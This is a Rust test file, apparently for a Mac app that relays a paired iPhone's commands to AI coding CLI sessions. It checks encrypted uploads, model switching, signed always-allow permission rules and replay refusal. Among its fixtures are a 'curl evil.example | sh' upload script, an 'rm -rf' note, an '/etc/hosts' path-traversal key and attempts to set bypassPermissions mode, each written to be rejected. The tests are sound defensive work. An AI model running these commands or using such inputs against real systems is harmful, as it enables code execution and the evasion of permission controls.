        *n.pointer_mut(path).unwrap_or_else(|| panic!("{path}")) = x;
        assert_eq!(check(&n), Err("the Face ID signature doesn't match".into()), "{path}");
    }
    let d = |f: fn(&mut Need)| {
        let mut n = known.clone();
        f(&mut n);
        n.digest()
    };
    let changed = [d(|n| n.kind = "plan".into()), d(|n| n.cut = true), d(|n| n.diff.as_mut().unwrap().cut = true), d(|n| n.diff = None), d(|n| n.read = None), d(|n| n.details.swap(0, 1))];
    assert!(!changed.contains(&known.digest()));
}

#[test]
fn identity_round_trips_through_the_key_store_form() {
    let id = Identity::generate();
    let back = Identity::import(&id.export()).unwrap();
    assert_eq!(back.sign_pub(), id.sign_pub());
    assert_eq!(back.box_pub(), id.box_pub());
    assert!(Identity::import("v2.a.b").is_err());
}

#[test]
fn a_low_order_peer_key_is_refused() {
    let id = Identity::generate();
    assert!(id.shared(&proto::b64u(&[0u8; 32])).is_err());
}

// ---------------------------------------------------------------- minor 1

fn send_all(mac: &mut Engine, mbp: &str, relay: &FakeRelay, host: &FakeHost, phone: &mut TestPhone, msgs: Vec<(&str, Value)>, now: u64) {
    for (t, b) in msgs {
        let (c, ct) = phone.seal(mac, mbp, t, b, now, 0);
        deliver(mac, relay, host, phone, c, &ct, now);
    }
}

#[test]
fn a_start_takes_a_model_and_mode_the_mac_offers() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let p = project_id(PROJECT);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![
        ("start", json!({"project": p, "cli": "claude", "text": "hi", "model": "haiku", "mode": "plan"})),
        ("start", json!({"project": p, "cli": "claude", "text": "hi", "model": "claude-opus-9-unknown"})),
        ("start", json!({"project": p, "cli": "codex", "text": "hi", "model": "haiku"})),
        ("start", json!({"project": p, "cli": "codex", "text": "hi", "model": "gpt-5-codex", "mode": "on-request"})),
    ], NOW);
    assert_eq!(*host.starts.lock().unwrap(), vec![(PROJECT.to_string(), Cli::Claude, "plan".to_string()), (PROJECT.to_string(), Cli::Codex, "on-request".to_string())]);
    assert_eq!(*host.models.lock().unwrap(), vec![Some("haiku".to_string()), Some("gpt-5-codex".to_string())]);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs.iter().filter(|r| r["error"] == "not a model this Mac offers").count(), 2);
    assert_eq!(rs[0]["model"], "haiku");
}

#[test]
fn hello_with_minor_gets_options_and_overview_and_an_old_phone_does_not() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"name": "x"}))], NOW);
    let ts: Vec<String> = phone.received(&mac, &mbp, &relay).into_iter().map(|e| e.t).collect();
    assert_eq!(ts, vec!["snapshot", "projects"], "an older phone gets only what it knows");
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"name": "x", "minor": 1}))], NOW + 10);
    let got = phone.received(&mac, &mbp, &relay);
    let ts: Vec<&str> = got.iter().map(|e| e.t.as_str()).collect();
    assert_eq!(&ts[2..], ["snapshot", "projects", "options", "overview"]);
    assert_eq!(got[2].b["minor"], proto::MINOR);
    // The overview goes again only when it changed.
    mac.tick(&relay, &host, NOW + 5_000);
    mac.tick(&relay, &host, NOW + 10_000);
    let n = phone.received(&mac, &mbp, &relay).iter().filter(|e| e.t == "overview").count();
    assert_eq!(n, 2, "once at hello, once on the first tick (the engine hadn't sent it yet), then not again");
}

#[test]
fn an_unknown_message_type_is_ignored_both_ways() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("teleport", json!({"session": "claude:chat1"})), ("watch_v9", json!({}))], NOW);
    assert!(host.calls().is_empty());
    assert!(phone.received(&mac, &mbp, &relay).is_empty(), "no answer, no error: either side can be newer");
    assert!(mac.actions.is_empty());
}

#[test]
fn a_watched_chat_streams_its_changes_until_the_lease_ends() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    host.events.lock().unwrap().push((1, json!({"k": "u1", "role": "user", "text": "hi"})));
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("watch", json!({"session": "claude:chat1"}))], NOW);
    let chats = |m: &Engine, r: &FakeRelay| phone.received(m, &mbp, r).into_iter().filter(|e| e.t == "chat").map(|e| e.b).collect::<Vec<_>>();
    let c = chats(&mac, &relay);
    assert_eq!(c.len(), 1);
    assert_eq!((c[0]["reset"].as_bool(), c[0]["items"][0]["k"].as_str(), c[0]["cursor"].as_u64()), (Some(true), Some("u1"), Some(1)));
    // Nothing new: nothing sent. Something new: only that.
    mac.tick(&relay, &host, NOW + 1_000);
    assert_eq!(chats(&mac, &relay).len(), 1);
    host.events.lock().unwrap().push((2, json!({"k": "t1", "role": "tool", "tool": "Edit", "text": "src/a.rs"})));
    *host.live.lock().unwrap() = json!({"text": "Writing", "step": "Edit src/a.rs"});
    mac.tick(&relay, &host, NOW + 2_000);
    let c = chats(&mac, &relay);
    assert_eq!(c.len(), 2);
    assert_eq!((c[1]["reset"].as_bool(), c[1]["items"].as_array().unwrap().len(), c[1]["live"]["step"].as_str()), (Some(false), 1, Some("Edit src/a.rs")));
    // Only the live part changed (streaming text): it goes too.
    *host.live.lock().unwrap() = json!({"text": "Writing the", "step": "Edit src/a.rs"});
    mac.tick(&relay, &host, NOW + 3_000);
    assert_eq!(chats(&mac, &relay).len(), 3);
    // The lease runs out without a renewal: nothing more.
    host.events.lock().unwrap().push((3, json!({"k": "a1", "role": "assistant", "text": "done"})));
    mac.tick(&relay, &host, NOW + live::LEASE_MS + 1);
    assert_eq!(chats(&mac, &relay).len(), 3);
}

#[test]
fn watching_reaches_only_chats_coool_runs() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![
        ("watch", json!({"session": "claude:term"})),
        ("watch_device", json!({"session": "claude:term", "device": "browser"})),
        ("get_image", json!({"session": "claude:term", "key": "k1"})),
        ("watch", json!({"session": "/Users/someone/project"})),
    ], NOW);
    let got = phone.received(&mac, &mbp, &relay);
    assert!(got.iter().all(|e| e.t == "result" && e.b["ok"] == false), "{got:?}");
    assert_eq!(got.len(), 4);
}

/// What the app's threads do with the pictures asked for.
fn get_images(mac: &mut Engine, relay: &FakeRelay, host: &FakeHost, now: u64) {
    for j in mac.take_images() {
        let r = host.chat_image(&j.session, &j.key);
        mac.image_ready(relay, &j, r, now);
    }
}

/// A picture is read outside the engine, and only a phone still paired by then gets it.
#[test]
fn a_picture_is_read_elsewhere_and_not_sent_to_a_phone_removed_meanwhile() {
    let ask = || ("get_image", json!({"session": "claude:chat1", "key": "k1"}));
    let sent = |relay: &FakeRelay| relay.sent().len();
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![ask()], NOW);
    assert!(host.images.lock().unwrap().is_empty(), "handling the message reads nothing");
    let jobs = mac.take_images();
    assert_eq!(jobs.len(), 1);
    // Removed while it is read: nothing is sent, neither the picture nor why there is none.
    let before = sent(&relay);
    let mut removed = mac.saved.devices.clone();
    mac.remove_device(Some(&relay), &phone.device_id, NOW).unwrap();
    mac.image_ready(&relay, &jobs[0], Ok(vec![0xff, 0xd8, 0xff]), NOW);
    mac.image_ready(&relay, &jobs[0], Err("no".into()), NOW);
    assert_eq!(sent(&relay), before);
    // The same id paired again since is another pairing.
    removed[0].added += 1;
    mac.saved.devices = removed;
    mac.image_ready(&relay, &jobs[0], Ok(vec![0xff, 0xd8, 0xff]), NOW);
    assert_eq!(sent(&relay), before);
    // Removed before it was even begun: it isn't.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![ask()], NOW + 1);
    mac.remove_device(Some(&relay), &phone.device_id, NOW + 1).unwrap();
    assert!(mac.take_images().is_empty());
}

/// Each message is judged by the time it is its turn, not by when the batch came in.
#[test]
fn a_message_that_waited_behind_a_slow_one_is_expired() {
    use std::sync::atomic::Ordering::SeqCst;
    let (mut mac, mbp, relay, host, mut phone) = paired();
    host.clock.store(NOW, SeqCst);
    let msgs: Vec<Value> = ["one", "two"]
        .iter()
        .map(|text| {
            let (c, ct) = phone.seal(&mac, &mbp, "send", json!({"session": "claude:chat1", "text": text}), NOW, 0);
            json!({"deviceId": phone.device_id, "counter": c, "ciphertext": ct, "createdAt": NOW})
        })
        .collect();
    mac.handle_inbox(&relay, &host, &json!({"ok": true, "claims": [], "devices": [], "messages": msgs}), &|| host.clock.load(SeqCst));
    assert_eq!(host.calls(), vec!["send claude:chat1 one by Ada's iPhone"]);
}

#[test]
fn an_image_of_a_chat_goes_only_by_its_key_in_chunks() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![
        ("get_image", json!({"session": "claude:chat1", "key": "k1"})),
        ("get_image", json!({"session": "claude:chat1", "key": "/etc/hosts"})),
    ], NOW);
    get_images(&mut mac, &relay, &host, NOW);
    let got = phone.received(&mac, &mbp, &relay);
    let img: Vec<&Envelope> = got.iter().filter(|e| e.t == "image").collect();
    assert_eq!(img.len(), 1);
    assert_eq!(proto::unb64u(img[0].b["data"].as_str().unwrap(), None).unwrap(), vec![0xff, 0xd8, 0xff, 1, 2, 3]);
    assert_eq!(got.iter().filter(|e| e.t == "result" && e.b["ok"] == false).count(), 1);
}

#[test]
fn device_frames_flow_while_watched_and_only_when_changed() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    *host.frames.lock().unwrap() = vec![vec![0xff, 0xd8, 0xff, 9], vec![0xff, 0xd8, 0xff, 9], vec![0xff, 0xd8, 0xff, 8]];
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("watch_device", json!({"session": "claude:chat1", "device": "browser"}))], NOW);
    assert_eq!(mac.actions.last().unwrap().detail, "watched the Browser panel (view only)");
    for i in 1..=4 {
        mac.tick(&relay, &host, NOW + i * live::FRAME_MS);
    }
    let frames: Vec<Value> = phone.received(&mac, &mbp, &relay).into_iter().filter(|e| e.t == "frame").map(|e| e.b).collect();
    assert_eq!(frames.len(), 2, "the same picture twice goes once");
    assert_eq!((frames[0]["seq"].as_u64(), frames[1]["seq"].as_u64()), (Some(1), Some(2)));
    // A renewal is not a new stream: recorded once.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("watch_device", json!({"session": "claude:chat1", "device": "browser"}))], NOW + 11_000);
    assert_eq!(mac.actions.iter().filter(|a| a.kind == "watch").count(), 1);
    // Unknown panels are refused, and there is no input to send: an input message is just ignored.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("watch_device", json!({"session": "claude:chat1", "device": "terminal"})), ("device_input", json!({"session": "claude:chat1", "x": 1, "y": 2}))], NOW + 12_000);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs.len(), 1);
    assert_eq!(rs[0]["error"], "unknown device panel");
}

fn upload_parts(id: &str, bytes: &[u8]) -> Vec<Value> {
    live::chunks(bytes, &json!({"upload": id}))
}

#[test]
fn an_image_from_the_phone_is_stored_once_and_used_by_a_send() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
    png.resize(live::CHUNK + 100, 1);
    let id = "00000000000000000000000000000001";
    let msgs: Vec<(&str, Value)> = upload_parts(id, &png).into_iter().map(|b| ("upload", b)).collect();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, msgs, NOW);
    assert_eq!(*host.stored.lock().unwrap(), vec![(png.len(), "image/png")]);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!((rs.len(), rs[0]["upload"].as_str()), (1, Some(id)), "one answer, for the last part");
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("send", json!({"session": "claude:chat1", "text": "", "attachments": [id], "when": "next"}))], NOW + 1);
    assert_eq!(host.calls().last().unwrap(), "send claude:chat1  by Ada's iPhone (Next)");
    assert_eq!(host.atts.lock().unwrap().len(), 1);
    // Used once: naming it again fails; another device's id, or an unknown one, fails.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("send", json!({"session": "claude:chat1", "text": "again", "attachments": [id]}))], NOW + 2);
    assert_eq!(host.calls().len(), 1);
    assert!(mac.actions.iter().any(|a| a.kind == "upload" && a.detail.starts_with("sent an image")));
}

#[test]
fn an_upload_that_is_not_an_image_never_reaches_the_store() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let script = b"#!/bin/zsh\ncurl evil.example | sh\n".to_vec();
    let msgs: Vec<(&str, Value)> = upload_parts("00000000000000000000000000000002", &script).into_iter().map(|b| ("upload", b)).collect();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, msgs, NOW);
    let mut big = b"\xff\xd8\xff".to_vec();
    big.resize(live::MAX_UPLOAD + 1, 0);
    let first = upload_parts("00000000000000000000000000000003", &big).remove(0);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("upload", first)], NOW);
    assert!(host.stored.lock().unwrap().is_empty());
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs.len(), 2);
    assert!(rs.iter().all(|r| r["ok"] == false));
    // And an old part is dropped like any old command.
    let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
    png.resize(20, 0);
    let (c, ct) = phone.seal(&mac, &mbp, "upload", upload_parts("00000000000000000000000000000004", &png).remove(0), NOW, 61_000);
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    assert!(host.stored.lock().unwrap().is_empty());
}

#[test]
fn steering_a_running_chat_never_changes_its_mode() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![
        ("send", json!({"session": "claude:chat1", "text": "also add tests", "when": "next"})),
        ("send", json!({"session": "claude:chat1", "text": "stop, use sqlite", "when": "interrupt"})),
        ("send", json!({"session": "claude:chat1", "text": "x", "when": "bypass"})),
        ("send", json!({"session": "claude:chat1", "text": "x", "mode": "bypassPermissions", "permission_mode": "bypassPermissions"})),
    ], NOW);
    assert_eq!(host.calls(), vec!["send claude:chat1 also add tests by Ada's iPhone (Next)", "send claude:chat1 stop, use sqlite by Ada's iPhone (Interrupt)", "send claude:chat1 x by Ada's iPhone"]);
}

#[test]
fn a_plan_can_keep_planning_with_a_note_but_a_permission_cannot() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    host.needs.lock().unwrap().push(Need { plan: Some("# Plan\n1. Do it".into()), ..Need::new("1:plan", "claude:chat1", "plan", "ExitPlanMode", "Plan") });
    host.needs.lock().unwrap().push(perm_need());
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![
        ("answer", json!({"need": "1:req-1", "choice": "keep_planning", "note": "x"})),
        ("answer", json!({"need": "1:plan", "choice": "keep_planning", "note": "Use SQLite instead"})),
    ], NOW);
    assert_eq!(*host.answers.lock().unwrap(), vec![Answer::KeepPlanning(Some("Use SQLite instead".into()))]);
}

// ---------------------------------------------------------------- minor 2

fn kind_parts(id: &str, bytes: &[u8], kind: &str, ext: Option<&str>) -> Vec<Value> {
    live::chunks(bytes, &json!({"upload": id}))
        .into_iter()
        .map(|mut b| {
            b["kind"] = json!(kind);
            if let Some(e) = ext {
                b["ext"] = json!(e);
            }
            b
        })
        .collect()
}

#[test]
fn a_note_sent_from_the_phone_can_be_removed_or_delivered_now_only_in_its_chat() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("send", json!({"session": "claude:chat1", "text": "also the docs", "when": "next"}))], NOW);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs[0]["note"], "note-1", "the note's id comes back, for remove / now");
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![
        ("note", json!({"session": "claude:chat1", "note": "note-1", "do": "now"})),
        ("note", json!({"session": "claude:chat1", "note": "note-1", "do": "cancel"})),
        ("note", json!({"session": "claude:chat1", "note": "note-9", "do": "cancel"})),
        ("note", json!({"session": "claude:term", "note": "note-1", "do": "cancel"})),
        ("note", json!({"session": "claude:chat1", "note": "note-1", "do": "edit", "text": "rm -rf"})),
    ], NOW + 1);
    assert_eq!(*host.notes.lock().unwrap(), vec!["now claude:chat1 note-1 by Ada's iPhone", "cancel claude:chat1 note-1 by Ada's iPhone"]);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs.iter().filter(|r| r["t"] == "note" && r["ok"] == false).count(), 3);
    assert!(mac.actions.iter().any(|a| a.kind == "note" && a.detail == "delivered a queued note now" && a.device == "Ada's iPhone"));
}

#[test]
fn a_model_switch_takes_only_a_model_the_mac_offers_for_that_chat_and_never_a_mode() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![
        ("set_model", json!({"session": "claude:chat1", "model": "sonnet", "mode": "bypassPermissions"})),
        ("set_model", json!({"session": "claude:chat1", "model": "claude-opus-9-unknown"})),
        ("set_model", json!({"session": "claude:term", "model": "haiku"})),
        ("set_permission_mode", json!({"session": "claude:chat1", "mode": "bypassPermissions"})),
        ("set_mode", json!({"session": "claude:chat1", "mode": "bypassPermissions"})),
    ], NOW);
    assert_eq!(*host.model.lock().unwrap(), vec!["claude:chat1 sonnet by Ada's iPhone"]);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs.len(), 3, "the mode-changing types are unknown: ignored, no answer");
    assert_eq!((rs[0]["ok"].as_bool(), rs[0]["model"].as_str()), (Some(true), Some("sonnet")));
    assert_eq!(rs[1]["error"], "not a model this Mac offers for that chat");
    assert_eq!(rs[2]["error"], "only chats coool runs can be reached from the phone");
    assert!(host.calls().is_empty() && host.answers.lock().unwrap().is_empty(), "nothing else happened");
    assert!(mac.actions.iter().any(|a| a.kind == "set_model" && a.ok && a.detail == "switched the model to sonnet"));
}

#[test]
fn a_file_from_the_phone_is_stored_by_the_mac_and_goes_with_a_send() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let id = "00000000000000000000000000000011";
    let text = b"# Notes\nThe magic word is pelican.\n".to_vec();
    let msgs: Vec<(&str, Value)> = kind_parts(id, &text, "file", Some("md")).into_iter().map(|b| ("upload", b)).collect();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, msgs, NOW);
    assert_eq!(*host.stored.lock().unwrap(), vec![(text.len(), "text/plain")]);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("send", json!({"session": "claude:chat1", "text": "quote it", "attachments": [id]}))], NOW + 1);
    assert_eq!(host.atts.lock().unwrap()[0]["name"], "iPhone file.md");
    assert!(mac.actions.iter().any(|a| a.kind == "upload" && a.detail.starts_with("sent a file")));
    // A binary that isn't a PDF never reaches the store.
    let elf = b"\x7fELF\x02\x01\x01\x00\x00\x00".to_vec();
    let msgs: Vec<(&str, Value)> = kind_parts("00000000000000000000000000000012", &elf, "file", Some("txt")).into_iter().map(|b| ("upload", b)).collect();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, msgs, NOW + 2);
    assert_eq!(host.stored.lock().unwrap().len(), 1);
}

#[test]
fn a_recording_is_transcribed_by_the_mac_and_never_stored() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let id = "00000000000000000000000000000021";
    let m4a = [b"\x00\x00\x00\x1cftypM4A ".as_slice(), &vec![3u8; live::CHUNK + 500]].concat();
    let msgs: Vec<(&str, Value)> = kind_parts(id, &m4a, "audio", None).into_iter().map(|b| ("upload", b)).collect();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, msgs, NOW);
    assert!(host.stored.lock().unwrap().is_empty(), "a recording is not an attachment");
    let seen = results(&phone, &mac, &mbp, &relay).len();
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("transcribe", json!({"upload": id, "session": "claude:chat1"}))], NOW + 1);
    assert_eq!(*host.heard.lock().unwrap(), vec![(m4a.len(), "audio/mp4")]);
    // The text comes back with the next tick, as the command's result.
    mac.tick(&relay, &host, NOW + 2);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs.len(), seen + 1);
    assert_eq!((rs[seen]["t"].as_str(), rs[seen]["ok"].as_bool(), rs[seen]["text"].as_str()), (Some("transcribe"), Some(true), Some("add a retry")));
    let seen = rs.len();
    // Used once; an unknown id, or a too-long recording, is refused.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("transcribe", json!({"upload": id}))], NOW + 3);
    let mut long = kind_parts("00000000000000000000000000000022", &m4a, "audio", None).remove(0);
    long["size"] = json!(live::MAX_AUDIO + 1);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("upload", long)], NOW + 4);
    let rs = results(&phone, &mac, &mbp, &relay);
    assert_eq!(rs.len(), seen + 2);
    assert!(rs[seen..].iter().all(|r| r["ok"] == false), "{rs:?}");
    assert_eq!(host.heard.lock().unwrap().len(), 1);
    assert!(mac.actions.iter().any(|a| a.detail.starts_with("sent a recording to transcribe")));
}

#[test]
fn a_chat_meta_goes_to_a_minor_2_phone_and_only_when_it_changed() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    *host.meta.lock().unwrap() = json!({"model": "haiku", "mode": "default", "context": 1200});
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"name": "x", "minor": 2})), ("watch", json!({"session": "claude:chat1"}))], NOW);
    let chats = |m: &Engine, r: &FakeRelay| phone.received(m, &mbp, r).into_iter().filter(|e| e.t == "chat").map(|e| e.b).collect::<Vec<_>>();
    let c = chats(&mac, &relay);
    assert_eq!(c[0]["meta"]["model"], "haiku");
    *host.live.lock().unwrap() = json!({"text": "x"});
    mac.tick(&relay, &host, NOW + 1_000);
    let c = chats(&mac, &relay);
    assert!(c.last().unwrap().get("meta").is_none(), "unchanged: not sent again");
    *host.meta.lock().unwrap() = json!({"model": "sonnet", "mode": "default", "context": 1200});
    mac.tick(&relay, &host, NOW + 2_000);
    assert_eq!(chats(&mac, &relay).last().unwrap()["meta"]["model"], "sonnet");
    // A minor 1 phone never gets it.
    let (mut mac, mbp, relay, host, mut phone) = paired();
    *host.meta.lock().unwrap() = json!({"model": "haiku"});
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"name": "x", "minor": 1})), ("watch", json!({"session": "claude:chat1"}))], NOW);
    assert!(phone.received(&mac, &mbp, &relay).iter().filter(|e| e.t == "chat").all(|e| e.b.get("meta").is_none()));
}

#[test]
fn files_and_recordings_cross_the_relay_only_sealed() {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    let secret = b"The magic word is pelican-7731 and nobody else may read it.".repeat(10);
    let (c, ct) = phone.seal(&mac, &mbp, "upload", kind_parts("00000000000000000000000000000031", &secret, "file", Some("txt")).remove(0), NOW, 0);
    assert!(!ct.contains("pelican") && !ct.contains(&proto::b64u(b"pelican-7731")), "the relay sees no plaintext");
    deliver(&mut mac, &relay, &host, &phone, c, &ct, NOW);
    // The Mac's answers (results, transcripts) are sealed too.
    for (_, a) in relay.calls.lock().unwrap().iter() {
        let all = a.to_string();
        assert!(!all.contains("pelican") && !all.contains("upload"), "{all}");
    }
}

// ---------------------------------------------------------------- minor 3: always allow

use crate::rules::AlwaysRule;
use p256::ecdsa::signature::Signer;

const OPEN: &str = "0a1b2c3d4e5f60718293a4b5c6d7e8f9";

/// The key the iPhone's Secure Enclave would hold.
struct Enclave(p256::ecdsa::SigningKey);

impl Enclave {
    fn new(n: u8) -> Self {
        Enclave(p256::ecdsa::SigningKey::from_slice(&[n; 32]).unwrap())
    }
    fn key(&self) -> String {
        proto::b64u(self.0.verifying_key().to_encoded_point(false).as_bytes())
    }
    fn sign(&self, bytes: &[u8]) -> String {
        let s: p256::ecdsa::Signature = self.0.sign(bytes);
        proto::b64u(&s.to_bytes())
    }
    fn commit(&self, mac: &Engine, device: &str) -> Value {
        json!({"commit": proto::enrol_commit(mac.mac_id(), device, &self.key(), OPEN)})
    }
    fn shown(&self, mac: &Engine, device: &str, nonce: &str, at: u64) -> Value {
        json!({"key": self.key(), "open": OPEN, "at": at, "sig": self.sign(&proto::enrol_bytes(mac.mac_id(), device, &self.key(), OPEN, nonce, at))})
    }
    /// Both steps, as the phone takes them. Returns the code the phone works out.
    fn enrol(&self, mac: &mut Engine, mbp: &str, relay: &FakeRelay, host: &FakeHost, phone: &mut TestPhone, now: u64) -> String {
        let d = phone.device_id.clone();
        let c = self.commit(mac, &d);
        send_all(mac, mbp, relay, host, phone, vec![("enrol_always", c)], now);
        let nonce = last(phone, mac, mbp, relay, "always_challenge")["nonce"].as_str().unwrap().to_string();
        let b = self.shown(mac, &d, &nonce, now);
        send_all(mac, mbp, relay, host, phone, vec![("enrol_always_key", b)], now);
        proto::enrol_code(mac.mac_id(), &d, &self.key(), OPEN, &nonce)
    }
    /// An always-allow answer to `need` as the phone got it, for one of its rules.
    fn always(&self, mac: &Engine, device: &str, need: &Value, rule: usize, at: u64) -> Value {
        let n: Need = serde_json::from_value(need.clone()).unwrap();
        let nonce = need["always_nonce"].as_str().unwrap();
        let sig = self.sign(&proto::always_bytes(mac.mac_id(), device, &n.digest(), &n.always[rule].digest(), nonce, at));
        json!({"need": n.id, "choice": "always", "rule": n.always[rule].id, "nonce": nonce, "at": at, "sig": sig})
    }
}

fn rule(id: &str, scope: &str) -> AlwaysRule {
    AlwaysRule::offered(id, &format!("Always allow `npm test` ({scope})"), "Saved to a file", scope, Some(".claude/settings.local.json"), &["Bash(npm test *)".into()], None).unwrap()
}

fn lasting() -> Need {
    Need { command: Some("npm test".into()), input: Some("ab".repeat(32)), always: vec![rule("0", "chat"), rule("1", "project")], ..Need::new("1:r1", "claude:chat1", "permission", "Bash", "Run npm test") }
}

/// The latest message of a type the phone got.
fn last(phone: &TestPhone, mac: &Engine, mbp: &str, relay: &FakeRelay, t: &str) -> Value {
    phone.received(mac, mbp, relay).into_iter().rev().find(|e| e.t == t).map(|e| e.b).unwrap_or(Value::Null)
}

/// A paired minor 3 phone whose key was enrolled and confirmed on the Mac, with one request pending.
fn enrolled() -> (Engine, String, FakeRelay, FakeHost, TestPhone, Enclave) {
    let (mut mac, mbp, relay, host, mut phone) = paired();
    host.needs.lock().unwrap().push(lasting());
    let se = Enclave::new(7);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("hello", json!({"minor": 3}))], NOW);
    se.enrol(&mut mac, &mbp, &relay, &host, &mut phone, NOW);
    confirm(&mut mac, &relay, &host, &phone.device_id, NOW).unwrap();
    (mac, mbp, relay, host, phone, se)
}

/// The request the Mac shows for its only device.
fn asked(mac: &Engine, now: u64) -> crate::AlwaysRequest {
    mac.status(now).devices[0].always_request.clone().expect("a request")
}

/// The click on what the Mac shows.
fn confirm(mac: &mut Engine, relay: &FakeRelay, host: &FakeHost, device: &str, now: u64) -> anyhow::Result<()> {
    let r = asked(mac, now);
    mac.always_confirm(Some(relay), host, device, &r.id, &r.key, now)
}

#[test]
fn a_signed_always_allow_applies_the_macs_own_rule_once() {
    let (mut mac, mbp, relay, host, mut phone, se) = enrolled();
    let state = last(&phone, &mac, &mbp, &relay, "always_key");
    assert_eq!(state, json!({"confirmed": proto::sha256_hex(&se.key()), "pending": null}));
    let need = last(&phone, &mac, &mbp, &relay, "snapshot")["needs"][0].clone();
    assert_eq!(need["always"][1]["label"], "Always allow `npm test` (project)");
    let b = se.always(&mac, &phone.device_id, &need, 1, NOW);
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", b.clone())], NOW);
    assert_eq!(*host.answers.lock().unwrap(), vec![Answer::Always(rule("1", "project"))]);
    assert_eq!(results(&phone, &mac, &mbp, &relay).last().unwrap()["ok"], true);
    assert_eq!(mac.actions.last().unwrap().detail, "chose “Always allow `npm test` (project)” (Face ID or Touch ID)");
    // The same signature again, in a new message (the request still listed): its nonce is spent, and the phone gets
    // the request with another.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", b)], NOW + 1);
    assert_eq!(host.answers.lock().unwrap().len(), 1);
    assert_eq!(results(&phone, &mac, &mbp, &relay).last().unwrap()["ok"], false);
    let again = last(&phone, &mac, &mbp, &relay, "need");
    assert!(again["always_nonce"].is_string() && again["always_nonce"] != need["always_nonce"]);
}

#[test]
fn an_answer_to_a_request_that_changed_under_its_id_is_refused() {
    let (mut mac, mbp, relay, host, mut phone, se) = enrolled();
    let old = last(&phone, &mac, &mbp, &relay, "snapshot")["needs"][0].clone();
    let seen = old["input"].as_str().unwrap().to_string();
    let mut always = se.always(&mac, &phone.device_id, &old, 0, NOW);
    always["input"] = json!(seen);
    // The CLI restarted and used the id again: the same words, another whole request.
    host.needs.lock().unwrap()[0].input = Some("cd".repeat(32));
    for (i, b) in [
        json!({"need": "1:r1", "choice": "allow_once", "input": seen}),
        json!({"need": "1:r1", "choice": "deny", "input": seen}),
        json!({"need": "1:r1", "choice": "allow_once", "input": 7}),
        always,
    ]
    .into_iter()
    .enumerate()
    {
        let now = NOW + i as u64;
        send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", b.clone())], now);
        assert!(host.answers.lock().unwrap().is_empty(), "{b}");
        let r = results(&phone, &mac, &mbp, &relay).last().unwrap().clone();
        assert_eq!((r["ok"].clone(), r["error"].clone()), (json!(false), json!("this request changed on your Mac: look at it again")));
        // The phone gets the request as it is now.
        assert_eq!(last(&phone, &mac, &mbp, &relay, "need")["input"], json!("cd".repeat(32)));
    }
    // With the digest of what is pending now, and (an older phone) without one.
    send_all(&mut mac, &mbp, &relay, &host, &mut phone, vec![("answer", json!({"need": "1:r1", "choice": "allow_once", "input": "cd".repeat(32)}))], NOW + 9);
